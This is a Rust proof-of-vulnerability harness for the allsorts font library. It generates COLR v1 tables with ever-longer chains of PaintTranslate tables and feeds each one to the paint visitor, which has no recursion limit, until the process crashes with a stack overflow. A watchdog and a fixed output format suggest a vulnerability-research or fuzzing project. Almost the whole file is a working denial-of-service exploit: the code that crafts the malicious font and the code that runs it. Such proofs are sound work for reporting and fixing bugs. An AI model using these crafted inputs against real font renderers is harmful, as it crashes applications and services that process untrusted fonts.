// PoV: allsorts / colr — COLR v1 paint tree: long acyclic chain of n distinct PaintTranslate tables ending in PaintSolid; Paint::visit has no depth counter
// Amplifier: COLR v1 paint tree: long acyclic chain of n distinct PaintTranslate tables ending in PaintSolid; Paint::visit has no depth counter
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-colr        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    fn be16(v: u16) -> [u8; 2] { v.to_be_bytes() }
    fn be32(v: u32) -> [u8; 4] { v.to_be_bytes() }
    let mut b = Vec::with_capacity(44 + 8 * n + 5);
    // COLR header (34 bytes)
    b.extend_from_slice(&be16(1));
    b.extend_from_slice(&be16(0));
    b.extend_from_slice(&be32(0));
    b.extend_from_slice(&be32(0));
    b.extend_from_slice(&be16(0));
    b.extend_from_slice(&be32(34));
    b.extend_from_slice(&be32(0));
    b.extend_from_slice(&be32(0));
    b.extend_from_slice(&be32(0));
    b.extend_from_slice(&be32(0));
    // BaseGlyphList (base offset 34)
    b.extend_from_slice(&be32(1));
    b.extend_from_slice(&be16(0));
    b.extend_from_slice(&be32(10));
    // n PaintTranslate tables
    for _ in 0..n {
        b.push(14);
        b.extend_from_slice(&[0x00, 0x00, 0x08]);
        b.extend_from_slice(&be16(0));
        b.extend_from_slice(&be16(0));
    }
    // terminal PaintSolid
    b.push(2);
    b.extend_from_slice(&be16(0));
    b.extend_from_slice(&be16(0));
    b
}

fn consume(data: &[u8]) -> Result<(), String> {
    use allsorts::binary::read::ReadScope;
    use allsorts::error::ParseError;
    use allsorts::outline::{OutlineBuilder, OutlineSink};
    use allsorts::pathfinder_geometry::line_segment::LineSegment2F;
    use allsorts::pathfinder_geometry::transform2d::Transform2F;
    use allsorts::pathfinder_geometry::vector::Vector2F;
    use allsorts::tables::colr::{
        Color, ColrTable, CompositeMode, ConicGradient, LinearGradient, Painter, RadialGradient,
    };
    use allsorts::tables::cpal::CpalTable;
    use allsorts::tables::variable_fonts::OwnedTuple;
    use allsorts::tables::cpal::Palette;

    fn be16(v: u16) -> [u8; 2] { v.to_be_bytes() }
    fn be32(v: u32) -> [u8; 4] { v.to_be_bytes() }

    fn cpal_bytes() -> Vec<u8> {
        let mut b = Vec::new();
        b.extend_from_slice(&be16(0));
        b.extend_from_slice(&be16(1));
        b.extend_from_slice(&be16(1));
        b.extend_from_slice(&be16(1));
        b.extend_from_slice(&be32(14));
        b.extend_from_slice(&be16(0));
        b.extend_from_slice(&[0x00, 0x00, 0x00, 0xFF]);
        b
    }

    struct NullPainter;
    impl OutlineSink for NullPainter {
        fn move_to(&mut self, _to: Vector2F) {}
        fn line_to(&mut self, _to: Vector2F) {}
        fn quadratic_curve_to(&mut self, _ctrl: Vector2F, _to: Vector2F) {}
        fn cubic_curve_to(&mut self, _ctrl: LineSegment2F, _to: Vector2F) {}
        fn close(&mut self) {}
    }
    impl Painter for NullPainter {
        type Layer = ();
        type Error = ParseError;
        fn fill(&mut self, _color: Color) -> Result<(), Self::Error> { Ok(()) }
        fn linear_gradient(&mut self, _g: LinearGradient<'_>, _p: Palette<'_, '_>) -> Result<(), Self::Error> { Ok(()) }
        fn radial_gradient(&mut self, _g: RadialGradient<'_>, _p: Palette<'_, '_>) -> Result<(), Self::Error> { Ok(()) }
        fn conic_gradient(&mut self, _g: ConicGradient<'_>, _p: Palette<'_, '_>) -> Result<(), Self::Error> { Ok(()) }
        fn clip(&mut self) -> Result<(), Self::Error> { Ok(()) }
        fn new_path(&mut self) -> Result<(), Self::Error> { Ok(()) }
        fn begin_layer(&mut self) -> Result<(), Self::Error> { Ok(()) }
        fn end_layer(&mut self) -> Result<Self::Layer, Self::Error> { Ok(()) }
        fn compose_layers(&mut self, _backdrop: Self::Layer, _source: Self::Layer, _mode: CompositeMode) -> Result<(), Self::Error> { Ok(()) }
        fn push_state(&mut self) -> Result<(), Self::Error> { Ok(()) }
        fn pop_state(&mut self) -> Result<(), Self::Error> { Ok(()) }
        fn transform(&mut self, _t: Transform2F) -> Result<(), Self::Error> { Ok(()) }
        fn translate(&mut self, _dx: i16, _dy: i16) -> Result<(), Self::Error> { Ok(()) }
        fn scale(&mut self, _sx: f32, _sy: f32, _center: Option<(i16, i16)>) -> Result<(), Self::Error> { Ok(()) }
        fn rotate(&mut self, _angle: f32, _center: Option<(i16, i16)>) -> Result<(), Self::Error> { Ok(()) }
        fn skew(&mut self, _ax: f32, _ay: f32, _center: Option<(i16, i16)>) -> Result<(), Self::Error> { Ok(()) }
    }
    struct NullGlyphs;
    impl OutlineBuilder for NullGlyphs {
        type Error = ParseError;
        type Output = ();
        fn visit<S: OutlineSink>(&mut self, _glyph_index: u16, _tuple: Option<&OwnedTuple>, _sink: &mut S) -> Result<Self::Output, Self::Error> { Ok(()) }
    }

    let cpal_data = cpal_bytes();
    let colr = match ReadScope::new(data).read::<ColrTable<'_>>() {
        Ok(t) => t,
        Err(e) => return Err(format!("colr parse: {e:?}")),
    };
    let cpal = match ReadScope::new(&cpal_data).read::<CpalTable<'_>>() {
        Ok(t) => t,
        Err(e) => return Err(format!("cpal parse: {e:?}")),
    };
    let Some(palette) = cpal.palette(0) else {
        return Err("no palette".into());
    };
    let glyph = match colr.lookup(0) {
        Ok(Some(g)) => g,
        Ok(None) => return Err("glyph 0 not a COLR glyph".into()),
        Err(e) => return Err(format!("lookup: {e:?}")),
    };
    let mut painter = NullPainter;
    let mut glyphs = NullGlyphs;
    match glyph.visit(&mut painter, &mut glyphs, palette) {
        Ok(()) => Ok(()),
        Err(e) => Err(format!("visit: {e:?}")),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
